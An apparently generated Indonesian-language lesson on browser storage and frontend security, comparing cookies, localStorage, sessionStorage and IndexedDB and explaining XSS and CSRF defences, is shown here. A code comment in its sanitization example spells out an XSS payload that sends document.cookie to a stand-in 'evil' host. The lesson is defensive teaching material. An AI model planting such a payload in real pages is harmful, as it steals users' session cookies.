---
type: Learning Lesson
title: 05 — Browser Storage & Frontend Security
description: Di mana sebaiknya menyimpan token sesi, preferensi tema, atau cache offline di browser? Salah memilih tempat penyimpanan di frontend bisa membuka celah pencurian akun lewat XSS atau CSRF.
tags:
  - frontend-engineering
status: active
generated:
  by: process:okf-bootstrap
  at: 2026-12-23T23:53:00+07:00
---

# 05 — Browser Storage & Frontend Security

Di mana sebaiknya menyimpan token sesi, preferensi tema, atau cache offline di browser? Salah memilih tempat penyimpanan di frontend bisa membuka celah pencurian akun lewat **XSS** atau **CSRF**.

---

## 1. Teori & Cara Kerja

### A. Perbandingan Penyimpanan di Browser

| Storage | Kapasitas | Akses oleh JS? | Dikirim Otomatis ke Server? | Cocok Untuk |
| :--- | :--- | :--- | :--- | :--- |
| **HttpOnly Cookie** | ~`4 KB` per cookie | **Tidak** (terlindungi dari JS/XSS!) | **Ya** (setiap request ke domain terkait) | **Refresh Token / Session ID** |
| **localStorage** | ~`5–10 MB` | Ya (`window.localStorage`) | Tidak | Preferensi UI non-sensitif (tema *dark/light*) — **hindari untuk token rahasia** |
| **sessionStorage** | ~`5–10 MB` | Ya (hilang saat tab ditutup) | Tidak | State form sementara per tab |
| **IndexedDB** | Ratusan MB–GB | Ya (asinkron) | Tidak | Cache offline, data terstruktur besar (PWA, *local-first app*) |

### B. Pertahanan Keamanan Utama di Frontend
1. **XSS (*Cross-Site Scripting*):** Penyerang menyuntikkan skrip berbahaya (mis. lewat `innerHTML` atau `v-html` tanpa sanitasi).
   - **Mitigasi:** Selalu *escape* output, sanitasi HTML dengan `DOMPurify` jika wajib merender rich-text, dan pasang header **CSP (*Content-Security-Policy*)** yang membatasi sumber skrip yang boleh dieksekusi.
2. **CSRF (*Cross-Site Request Forgery*):** Situs jahat memaksa browser korban mengirim request ber-cookie ke situs kita.
   - **Mitigasi:** Set cookie sesi dengan **`SameSite=Lax`** (atau `Strict`), **`HttpOnly`**, **`Secure`**, serta gunakan *CSRF token* untuk aksi sensitif jika lintas-origin.

---

## 2. Contoh Sederhana: Sanitasi Aman Sebelum Render HTML

```ts
import DOMPurify from 'dompurify'

// BURUK: membuka celah XSS jika userInput berisi <img src=x onerror="fetch('https://evil/?c='+document.cookie)">
function renderUnsafe(el: HTMLElement, userInput: string) {
  el.innerHTML = userInput
}

// BAIK: gunakan textContent untuk teks biasa, atau DOMPurify jika memang butuh HTML
function renderSafeText(el: HTMLElement, userInput: string) {
  el.textContent = userInput
}

function renderSafeHtml(el: HTMLElement, markdownHtml: string) {
  el.innerHTML = DOMPurify.sanitize(markdownHtml)
}
```

---

## 3. Studi Kasus Nyata: *Mengamankan Autentikasi SPA*

Menyimpan `access_token` atau `refresh_token` di `localStorage` membuat satu celah XSS (bahkan dari skrip pihak ketiga/analytics yang disusupi) langsung dapat mencuri seluruh token user. Arsitektur yang lebih aman:
- Simpan **Session ID / Refresh Token** di **`HttpOnly; Secure; SameSite=Lax` Cookie** (tidak bisa dibaca JavaScript).
- Jika memakai *access token* berumur pendek (mis. 5–15 menit), simpan hanya di **memori RAM JavaScript** (bukan `localStorage`) dan perbarui diam-diam lewat endpoint `/auth/refresh` yang membaca `HttpOnly` cookie.

---

## 4. Cek Pemahaman

1. Mengapa menyimpan *session token* di `localStorage` berisiko lebih tinggi terhadap serangan **XSS** dibandingkan `HttpOnly` cookie?
2. Apa fungsi atribut **`SameSite=Lax`** pada cookie sesi dalam mencegah serangan **CSRF**?
3. Kapan sebaiknya memilih **IndexedDB** dibandingkan `localStorage`?
